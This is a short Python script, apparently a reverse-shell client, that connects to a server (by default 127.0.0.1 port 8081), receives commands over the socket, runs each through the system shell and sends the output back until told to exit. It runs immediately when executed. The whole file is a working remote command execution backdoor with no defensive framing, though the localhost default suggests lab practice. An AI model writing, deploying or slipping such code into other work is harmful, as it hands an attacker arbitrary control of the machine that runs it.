import socket
import subprocess

def start_client(server_ip='127.0.0.1', server_port=8081):
    client = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    client.connect((server_ip, server_port))
    print("[+] Connected to server")

    while True:
        command = client.recv(4096).decode()

        if command.lower() == 'exit':
            print("[+] Exiting...")
            break

        try:
            # Execute command and capture output
            process = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            output, error = process.communicate()

            # Send back output and error
            client.send(output + error if error else output)
        except Exception as e:
            client.send(str(e).encode())

    client.close()


start_client()
